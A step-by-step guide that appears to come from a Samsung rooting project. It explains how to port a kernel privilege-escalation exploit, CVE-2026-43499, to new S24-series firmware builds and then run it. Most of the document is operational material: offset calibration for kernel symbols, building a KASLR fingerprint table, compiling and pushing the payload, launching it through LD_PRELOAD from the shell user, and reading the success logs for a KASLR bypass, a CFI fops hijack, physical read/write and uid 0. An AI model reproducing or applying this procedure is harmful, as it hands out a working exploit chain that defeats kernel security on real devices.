# Complete Firmware Adaptation Guide (Step by Step)

> Intended audience: anyone with an **unsupported** Samsung S24-series (or related) device who wants to achieve bootloader-unlock-free root.
> Follow this guide from scratch to "successfully root your own device", and learn the **criteria for every step** (which log line indicates success and which indicates an incorrect offset).
>
> Related reading: `ADAPTATION_GUIDE.md` (original, pitfall-by-pitfall account for the DZF2 generation), `ADAPTATION_PLAYBOOK.md` (cross-generation summary), `KSUD_UPGRADE.md` (KernelSU driver upgrades).

---

## 0. First understand what "adaptation" actually involves

This exploit (CVE-2026-43499) depends on **the locations of several symbols in the kernel image**. These locations change with the **kernel build**, so:

> **A payload is compiled for "a particular kernel image", not for "a particular device model".**

This leads to three iron rules (**read all of them before proceeding**):

| Iron rule | Explanation | Counterexample |
| --- | --- | --- |
| **Calibrate by kernel build** | Kernels with the same build number → same offsets | Both DZF2: mainland China `kmalloc_caches=0x0176cbb8`, Hong Kong `0x0176c6f8` |
| **One build works across the S24 series** | S9210 / S9260 / S9280 (e1q/e2q/e3q): **the same build number can be used across models** | Cloud testing: DZH3 on both S9280 and S9210 works with the mainland China DZF2 payload |
| **Mainland China ↔ international variants are not interchangeable** | Only two variants: "mainland China" and "international"; **Hong Kong/Taiwan and Western international variants can share payloads** | International S928B with mainland China payload → fails |

**First determine which case applies to you** (this determines the amount of work):

| Path | Condition | Effort |
| --- | --- | --- |
| **A. Ready to use** | Your build number is already on the support list | 0 |
| **B. Adjacent port** | Same KMI (e.g. both `android14-6.1`) + close kernel versions (e.g. 6.1.145 vs 6.1.157) | Half a day–1 day: check a few key offsets + verify on hardware |
| **C. Full calibration** | New KMI, or large offset differences | 1–3 days: complete the full process |

Decision basis: **the complete kernel version string** (`6.1.145-android14-11-3254743-abS9280ZCS6DZH3`).

---

## 1. Prerequisites

### 1.1 Tools (on Debian/Ubuntu)

```sh
# System packages
sudo apt install -y git python3 python3-pip lz4 perl curl jq llvm

# Working repository (self-contained: source + Makefile + fingerprint tool)
git clone https://github.com/BuSung-dev/Root-My-Galaxy-Payloads
cd Root-My-Galaxy-Payloads
# LLVM tools (nm/objdump, for symbol lookup and disassembly)
sudo apt install -y llvm
```

| Tool | Purpose | How to obtain |
| --- | --- | --- |
| **payload project (self-contained)** | exploit source + Makefile + fingerprint tool | `git clone https://github.com/BuSung-dev/Root-My-Galaxy-Payloads` |
| **Android NDK r29** | Compile the payload | Official zip; extract and set `ANDROID_NDK_HOME` |
| **vmlinux-to-elf** | **Recover a symbol-bearing ELF from the stripped kernel** (the most critical step) | `pip install vmlinux-to-elf` |
| **magiskboot** | Unpack the boot partition | `magiskboot` from [Magisk releases](https://github.com/topjohnwu/Magisk/releases) |
| `llvm-nm` / `llvm-objdump` | Symbol lookup / disassembly | `apt install llvm` |

> **The working environment is the RMG repository itself**—it includes `src/*.c` (exploit source), `src/targets/<target>/` (calibration for each target),
> `Makefile` (build, with a 104128 B size limit), and `tools/generate_p0_fingerprint.pl`.
> Run the commands below from that repository's root; `<target>` means `device codename-build string`, e.g. `e3q-S9280ZCS6DZH3`.

### 1.2 Hardware and account

- A **target device** (verification must be on real hardware; an emulator is no use)
- **Developer options → USB debugging** enabled, and visible in `adb devices`
- Ability to download the firmware's **AP package** (SamFW / samloader / Frija, etc.)

> The verification stage **does not need the app or KernelSU**: run the payload directly via `LD_PRELOAD` in the shell domain (uid 2000); check the logs to determine success.

---

## 2. Step 1: Gather information

Read these values on the device (`adb shell getprop <name>`):

```sh
adb shell getprop ro.product.model            # SM-S9280
adb shell getprop ro.product.device           # e3q ← device codename; determines target directory name
adb shell getprop ro.build.version.incremental # S9280ZCS6DZH3 ← build string
adb shell getprop ro.bootloader               # S9280ZCS6DZH3
adb shell getprop ro.build.version.release    # 16
adb shell getprop ro.build.version.security_patch
adb shell cat /proc/version                   # Complete kernel version ← most important
```

`/proc/version` output looks like:

```
Linux version 6.1.145-android14-11-3254743-abS9280ZCS6DZH3 (build-user@build-host) ...
             └──┬──┘ └────┬────┘ └──┬──┘ └────────┬────────┘
           kernel version      KMI      build number        vermagic suffix
```

**Record the values in a table** (you will need them later for `target.h` and the documentation):

| Item | Value |
| --- | --- |
| Model / codename | SM-S9280 / e3q |
| Build string | S9280ZCS6DZH3 |
| Kernel version | 6.1.145 |
| KMI | android14-6.1 |
| Build number | 3254743 |
| Regional variant | Mainland China (middle segment `ZCS`) / international (`ZHS`/`XXS`/`USQ`…) |

> **How to identify the regional variant**: positions 4–6 of the build string; starting with `ZCS`/`ZCU` = mainland China, anything else = international. Mainland China and international variants are not interchangeable, so **identify yours first** and do not test a payload from the wrong variant.

**Then check the existing support list** (RMG repository `support/targets-v3.json`): if the same build number exists → use it and finish. Otherwise, continue to the next step.

---

## 3. Step 2: Obtain the kernel image

### 3.1 Extract boot

The AP package is a **doubly compressed tar** (outer tar + inner LZ4 members); extracting by entry offset is the most reliable:

```sh
# 1) Unpack the outer archive to get the .lz4 members
tar --lz4 -xvf AP_S9280ZCS6DZH3_*.tar.md5 boot.img.lz4 2>/dev/null || \
  (mkdir -p ap && cd ap && tar -xf ../AP_S9280ZCS6DZH3_*.tar.md5 boot.img.lz4)

# 2) Decompress LZ4 to get boot.img
lz4 -d boot.img.lz4 boot.img

# 3) Use magiskboot to unpack the kernel
magiskboot unpack boot.img
ls -la kernel        # ← This is the kernel, but it is usually still LZ4-compressed
```

> If `kernel` does not start with `\x7fELF`, it has another compression layer:
> ```sh
> file kernel && lz4 -d kernel kernel.raw    # May be gzip, depending on the image
> ```

### 3.2 Criteria

```sh
strings -a kernel.raw | head -1        # Should contain "Linux version 6.1.145-android14-11-..."
stat -c%s kernel.raw                   # S24 DZF2 is about 38,005,248 bytes (reference only)
```

---

## 4. Step 3: Recover the symbol-bearing ELF (**most critical step**)

**Without symbols, calibration cannot proceed.** The kernel image is a raw binary (its symbol table has been stripped); recover it using kallsyms:

```sh
vmlinux-to-elf kernel.raw vmlinux_<build>.elf
```

### Criteria

```sh
llvm-nm vmlinux_<build>.elf | wc -l                       # Should return tens of thousands
llvm-nm vmlinux_<build>.elf | grep -E " (kmalloc_caches|init_task|nfnetlink_log)$"
```

You must be able to find `kmalloc_caches`, `init_task`, and `nfnetlink_log`. If not, recovery failed: try another `vmlinux-to-elf` version or confirm the image is complete.

---

## 5. Step 4: Calibrate symbol by symbol → `target.h`

### 5.1 Required symbols

Find the **absolute addresses** of these symbols in the ELF, then subtract the kernel base `KIMAGE_TEXT_BASE = 0xffffffc008000000` to get the offsets:

```sh
llvm-nm vmlinux_dzh3.elf | grep -E " (kmalloc_caches|init_task|nfnetlink_log|pipe_fcntl|ashmem_misc_fops)$"
```

| Symbol | Corresponding macro | Purpose | Must verify? |
| --- | --- | --- | --- |
| `kmalloc_caches` | `KMALLOC_CACHES_OFF` | Anchor for the pipe/page oracle | **Required** |
| `nfnetlink_log` | `SLIDE_NFULNL_LOGGER_OFF` | KASLR slide prediction (tracefs path) | **Required** |
| `init_task` | `INIT_TASK_OFF` | Locate the root task group | **Required** |
| `ashmem_misc_fops` | `ASHMEM_MISC_FOPS_OFF` | CFI fops hijack target | **Required** |
| Kernel base | `KIMAGE_TEXT_BASE` | Usually unchanged | Verify |
| Physical load base | `P0_KERNEL_PHYS_LOAD` | 0xa8000000 / 0x80080000 | Verify (depends on device memory layout) |

The remaining macros (`PIPE_DRAIN_SLABS`, `SLIDE_*`, `MM_STRUCT_SZ`, `SLIDE_WAITER_CORE`, etc.) are **platform-level tuning parameters** and can generally be reused for the same KMI; `P0_ORACLE_PROBE_OFFSET` (usually `0x1f0000`) is paired with the fingerprint table.

### 5.2 Create a new target.h

**Copy the closest existing target**, then change only the required macros (from the RMG repository root):

```sh
cp -r src/targets/e3q-S9280ZCS6DZF2 src/targets/e3q-S9280ZCS6DZH3
$EDITOR src/targets/e3q-S9280ZCS6DZH3/target.h
```

**Three things you must change** (omitting any makes troubleshooting difficult):

1. `BUILD_VARIANT_LABEL` → `"e3q-S9280ZCS6DZH3-app-physical-p0-oracle"` (use it in logs to confirm which calibration is running)
2. `KMALLOC_CACHES_OFF` / `SLIDE_NFULNL_LOGGER_OFF` / `INIT_TASK_OFF` / `ASHMEM_MISC_FOPS_OFF` → values found in the previous step
3. `BUILD_FINGERPRINT` → change to your fingerprint string

Example (compare the differences between two targets):

```c
#define KIMAGE_TEXT_BASE        0xffffffc008000000ULL   // Usually unchanged
#define KMALLOC_CACHES_OFF      0x0176cbb8ULL           // ← Mainland China DZF2; Hong Kong is 0x0176c6f8
#define SLIDE_NFULNL_LOGGER_OFF 0x016a61b8ULL           // ← Mainland China DZF2; Hong Kong DZE2 is 0x016a61e6
#define INIT_TASK_OFF           0x0224f8c0ULL
#define ASHMEM_MISC_FOPS_OFF    0x023bb5b0ULL
#define P0_ORACLE_PROBE_OFFSET  0x1f0000ULL             // Paired with the fingerprint table
#define P0_KERNEL_PHYS_LOAD     0xa8000000ULL
#define BUILD_VARIANT_LABEL     "e3q-S9280ZCS6DZH3-app-physical-p0-oracle"
```

> Use `make info` to confirm the target parsed by Makefile and the artifact path:
> ```sh
> ANDROID_NDK_HOME=<ndk> TARGET=e3q-S9280ZCS6DZH3 make info
> ```

---

## 6. Step 5: Generate the KASLR fingerprint table

The fingerprint table lets the payload compare 32×8 qwords against physical pages and infer the slide **without knowing it in advance**.

```sh
perl tools/generate_p0_fingerprint.pl kernel.raw 0x1f0000 \
     src/targets/e3q-S9280ZCS6DZH3/p0_fingerprint.h
```

- Parameters: `<raw kernel image> <probe offset (must match P0_ORACLE_PROBE_OFFSET)> <output header>`
- Output structure: `P0_FINGERPRINT_WORDS 8` + `p0_fingerprint_offsets[]` (32 rows)
- **Criteria**: check the match count on real hardware; ideally **32/32**. A much lower count indicates incorrect offsets or image.

---

## 7. Step 6: Build

```sh
export ANDROID_NDK_HOME=<ndk-r29>
TARGET=e3q-S9280ZCS6DZH3 make release     # For the app (size-optimized, symbols stripped)
TARGET=e3q-S9280ZCS6DZH3 make stable      # Stable build for real hardware (adds -DAPP_S928_STABLE_RACE=1)
```

| Artifact | Purpose | Size |
| --- | --- | --- |
| `build/<target>/cve-2026-43499-app.so` | App asset / normal verification | **Fixed at 104128 B** (enforced by `test ... -le 104128` + `truncate` in Makefile `release`) |
| `build/<target>/cve-2026-43499-app.stable.so` | Stable build for real hardware (more conservative race handling) | Same |
| `build/<target>/cve-2026-43499-root` | root helper (su daemon) | ~27 KB |

> Makefile **checks that the artifact does not exceed 104128 B, then pads it with `truncate`**; if it is too large, compilation fails — this is a hard limit; do not work around it.

> **The size limit is strict**: 104128 B is the fixed size for App assets; `truncate` pads or truncates. If code changes exceed the limit, compilation fails; do not work around it.

---

## 8. Step 7: Verify on real hardware (**core step**)

### 8.1 Push and run

```sh
adb push build/<target>/cve-2026-43499-app.so /data/local/tmp/cve-2026-43499
adb push build/<target>/cve-2026-43499-root          /data/local/tmp/
adb shell chmod 755 /data/local/tmp/cve-2026-43499 /data/local/tmp/cve-2026-43499-root

adb shell 'cd /data/local/tmp && \
  EXPLOIT_ATTEMPTS=24 \
  P0_ATTEMPT_TIMEOUT_SEC=45 \
  EXPLOIT_ATTEMPT_TIMEOUT_SEC=120 \
  CVE43499_ROOT_HELPER=/data/local/tmp/cve-2026-43499-root \
  LD_PRELOAD=/data/local/tmp/cve-2026-43499 /system/bin/sh -c true' 2>&1 | tee run.log
```

> `LD_PRELOAD` runs the exploit as a constructor when `sh` starts — in the **uid 2000 / shell domain** (permissive SELinux), a prerequisite for obtaining root.

### 8.2 Stage map: what each stopping point means

```
[+] slide-kaslr-ok              ← KASLR slide recovered (fingerprint matched)
[*] fresh physrw pipe page      ← Pipe memory preparation complete
[*] mm leaked=… object_index=N  ← mm_struct leak succeeded
[*] sk_buff reclaim sends=16/16 ← SKB reclaim complete
[*] kernel page prepare …       ← Controllable kernel page obtained
[*] app fops slide route …      ← fops route set up
[*] app fops slide attempt=… triggered=… verified=…   ← ★Race triggered and verified
[*] cfi write/read ret=35       ← Arbitrary read/write established
[*] pipe caches … selected=…    ← kmalloc cache located
[*] phys step pipe probe found=1← pipe_buffer located
[*] root umh result … socket=1  ← ★ Root succeeded
[+] exploit completed
[+] pipe physrw … uid=2000->0
```

### 8.3 Success criteria (**look only at this combination of lines**)

```
[+] exploit completed attempt=N/24
[+] root umh result wake=1 complete=1 retval=0 socket=1
[+] pipe physrw pid=… done=1 root=1 kaslr=1 read_ok=1 write_ok=1 rw64=1/1 uid=2000->0
```

### 8.4 Failure categories and remedies (based on statistics from 87 real cloud logs)

| Symptom | Meaning | Remedy |
| --- | --- | --- |
| `exploit attempt=N/24 failed status=…`, but each round has `triggered=1 verified=1`? No — only `triggered=1` | Race triggered, but **physrw was not established** | See next row |
| **`triggered=1 verified=0 step=8`** + `pipe physrw … done=0 root=0`, **repeatedly** | **The allocator did not provide a pairable page during this boot** — your payload is not wrong | **Reboot and try again in a new boot** (do not spend dozens of attempts on this boot) |
| `triggered=0` appears repeatedly | Race missed; probabilistic | Retry (successful cases took 1/1/1/3/11/23 attempts) |
| `pipe KernelSnitch sk_buff page leak failed`, 30–60 times **identically** | P0 leak failure = **offset mismatch** | Return to Step 4 and check offsets; confirm you used the correct mainland China/international variant |
| `slide tracefs pre-oracle unavailable; using physical scan` | tracefs prediction unavailable; falls back to physical scan | Success rate decreases; this is a normal path. If it is always unavailable, check tracefs permissions |
| No output for a long time after reaching a step | Hung (common after `fresh physrw pipe page`) | **Reboot and retry**; do not wait for the 15-minute timeout |
| `wait_requeue_pi ret=-1 errno=110` | futex wait timed out | Common with cross-family payloads; check whether the payload really matches your kernel line |

### 8.5 Verification checklist (check each item)

- [ ] `slide-kaslr-ok` appears (fingerprint matched; ideally 32/32)
- [ ] Seen `triggered=1 verified=1` at least once
- [ ] `exploit completed` appeared
- [ ] `retval=0 socket=1` or `done=1 root=1` appeared
- [ ] **Run it again** after a cold boot and confirm it still succeeds (repeatability)
- [ ] Failure points match the categories above (not an "offset mismatch")

---

## 9. Step 8: Integrate into the app (optional, but recommended)

If you only want to use it yourself, Step 8 is enough. To make it available to others, integrate it into the app:

### 9.1 Add the asset

```sh
cp build/e3q-S9280ZCS6DZH3/cve-2026-43499-app.stable.so \
   RootMyS9280/app/src/main/assets/cve-2026-43499-dzh3
```

Naming rule: `cve-2026-43499-<short-name>` (the short name is usually the last four characters of the build number, in lowercase). **Must be 104128 B**.

### 9.2 Add an enum entry

Add an entry to the `FirmwareVersion` enum in `RootViewModel.kt`:

```kotlin
S9280DZH3("cve-2026-43499-dzh3", "One UI 8.5", "All S24 series · Mainland China", "DZE2–DZH3",
          Region.CHINA, "ksud-selected"),
```

| Parameter | Rule |
| --- | --- |
| Asset name | Must match the filename in assets |
| **Adapted models** | Use **"All S24 series · Mainland China" / "All S24 series · International"**; do not specify individual models (payloads are calibrated by kernel, not model) |
| **Adapted range** | Covered build codes, using `start–end` for a range (e.g. `DZE2–DZH3`). The app uses this for **pre-launch build validation**; an incorrect range may block users by mistake |
| Region | `Region.CHINA` / `Region.HONGKONG_TAIWAN` |
| ksud | Choose by KMI: `6.1→ksud-selected`, `6.6→ksud-android15-6.6`, `5.15→ksud-android13-5.15`, `6.12→ksud-android16-6.12` |
| `tested` | Set to `true` only after verification on real hardware (unverified entries are hidden by default; enable them in Settings) |

`ksud-selected` is the **Samsung kdp variant of KernelSU v3.2.5** (with the 6.1 module embedded); when changing KMI, use the corresponding ksud.

---

## 10. Step 9: Contribute upstream (so everyone can use it)

Submit a contribution to [Root-My-Galaxy-Payloads](https://github.com/BuSung-dev/Root-My-Galaxy-Payloads):

```
src/targets/<target>/target.h            # Calibration
src/targets/<target>/p0_fingerprint.h    # Fingerprint table
src/targets/<target>/README.md           # Differences from the reference target
artifacts/<target>/cve-2026-43499-app.so # Payload (104128 B)
support/targets-v3.json                  # Registration entry (payloadId/models/kernelVersions/exploit/kernelsu)
docs/SM-<model>-<build>.md               # Adaptation report (evidence table + kernel chain + SHA256)
README.md                                # Add a row to the support table
```

The PR **must clearly state**: evidence from testing on the device (key success log lines), offset differences from the reference target, and coverage range. Use an already-merged PR as a template.

---

## 11. Troubleshooting quick reference (lessons from previous pitfalls)

| Pitfall | Symptom | Cause and fix |
| --- | --- | --- |
| **F_SETPIPE_SZ EPERM** | `EPERM` while preparing pipes; all 24 attempts fail | A **keeper process from the previous failed attempt still holds expanded pipes**, using up the uid 2000 page quota. Check for and kill leftover processes with the same uid before suspecting the kernel |
| **Orphaned work in worklist** | Random panic/reboot minutes after root | Real work collides with forged work injected into a shared worklist (the DSI display driver often uses the same pool). **Recheck that the list is still empty before injection**; if occupied, roll back and abandon; also **turn off the screen during execution** |
| **SELinux state changes back and forth** | Permissive changes back to Enforcing after late-load, su socket disconnects | This is normal KernelSU behavior (it restores Enforcing), not a failure |
| **Module vermagic mismatch** | `insmod` reports a version magic error | The module must match the kernel's vermagic/kernel line; ksud embeds `bin/aarch64/*_kernelsu.ko` with rust-embed, so changing KMI requires changing the module |
| **Size limit exceeded** | Build fails or artifact is truncated | App assets have a fixed size of **104128 B**; keep code size within the limit |
| **Macro overridden by `#ifndef`** | Changes to target.h have no effect | Macro definition order/overrides; printing `BUILD_VARIANT_LABEL` is the clearest check |
| **Wrong regional variant** | Same build number but consistent failure | Mainland China and international variants are not interchangeable; check the middle segment of the build string (`ZCS` = mainland China) |

---

## 12. Appendix

### A. One-shot end-to-end script (edit paths and run)

```sh
#!/bin/bash
set -euo pipefail
BUILD=ZCS6DZH3 ; TARGET=e3q-S9280$BUILD ; APK_AP=AP_S9280$BUILD
NDK=${ANDROID_NDK_HOME:?Set ANDROID_NDK_HOME}

# 1) Obtain the kernel
mkdir -p work && cd work
lz4 -d ../$APK_AP*.tar.md5 2>/dev/null || true
#  (AP is an LZ4 tar: first extract boot.img.lz4 by entry; adjust this for your actual package name)
lz4 -d boot.img.lz4 boot.img && magiskboot unpack boot.img
[ -f kernel ] || { echo "kernel not obtained"; exit 1; }
file kernel | grep -q ELF || lz4 -d kernel kernel.raw
[ -f kernel.raw ] || cp kernel kernel.raw

# 2) Recover symbols
vmlinux-to-elf kernel.raw vmlinux_$BUILD.elf
llvm-nm vmlinux_$BUILD.elf | grep -E " (kmalloc_caches|init_task|nfnetlink_log)$" || { echo "symbol recovery failed"; exit 1; }

# 3) Calibrate: check absolute symbol addresses (manually enter them in target.h)
llvm-nm vmlinux_$BUILD.elf | grep -E " (kmalloc_caches|init_task|nfnetlink_log|ashmem_misc_fops)$"

# 4) Fingerprint (from the RMG repository root)
mkdir -p src/targets/$TARGET
perl tools/generate_p0_fingerprint.pl work/kernel.raw 0x1f0000 \
     src/targets/$TARGET/p0_fingerprint.h

# 5) Build
TARGET=$TARGET ANDROID_NDK_HOME=$NDK make stable
ls -l build/$TARGET/
```

### B. Glossary

| Term | Meaning |
| --- | --- |
| **KMI** | Kernel Module Interface, e.g. `android14-6.1`. Modules/ksud are separated by KMI and are not interchangeable |
| **vermagic** | Kernel version magic string checked when loading a module; must match the target kernel line |
| **slide** | KASLR offset; the kernel's load address is randomized on every boot |
| **P0 / P0 oracle** | First-stage physical page leak, used to obtain the kernel physical base |
| **physrw** | Physical read/write primitive; used in the root stage to rewrite the current task's uid |
| **kdp** | Samsung KDP/RKP/DEFEX-related variant; the module must use no-patch-text to load on these models |
| **Stage map** | The `[+] / [*]` milestones in logs, used to locate where execution is stuck |

### C. Existing target references (compare differences directly)

| target | Model | Kernel | Notes |
| --- | --- | --- | --- |
| `e3q-S9280ZCS6DZF2` | S9280 mainland China | 6.1.145 | **Baseline**, most pitfalls documented |
| `e3q-S9280ZCS6DZG1` | S9280 mainland China | 6.1.145 | Uses the DZF2 payload |
| `e3q-S9280ZHS4CZA1` | S9280 Hong Kong/Taiwan | 6.1.128 | Data segment differs from mainland China CZA1 by +0x10000 |
| `e3q-S9280ZCS4CZA1` | S9280 mainland China | 6.1.128 | Calibration complete; P0 leak still has issues |
| `e3q-S9280ZHS6DZE2` | S9280 Hong Kong/Taiwan | 6.1.145 | Shared by Hong Kong/Taiwan |
| `e1q-S9210ZCU4BYH7` | S9210 mainland China | 6.1.99 | One UI 7 |
| `S9310ZCSCCZG1` | S25 mainland China | 6.6.98 | `struct page` slab_cache offset 0x08; KSU uses the 6.6 module |

### D. Targets not yet done; contributions welcome

- **S9280/S9210 mainland China DZH3** (6.1.145): currently "works by luck" with the DZF2 payload; **lacks independent calibration**
- **International S9260 CZC1** (6.1.128): no payload at all
- Other builds you have access to

---

## Conclusion

Adaptation boils down to two things: **symbol calibration** (using vmlinux-to-elf + item-by-item comparison) and **environment troubleshooting** (evidence → diagnosis → fix).
With correct calibration, the chain works; with thorough troubleshooting, when it fails you can immediately identify where it stopped and what to do next — instead of "just try a few more times".

When reporting a problem, include the **complete run log**: it already contains the model, firmware, kernel, and output from each stage, making it much more useful than a description.
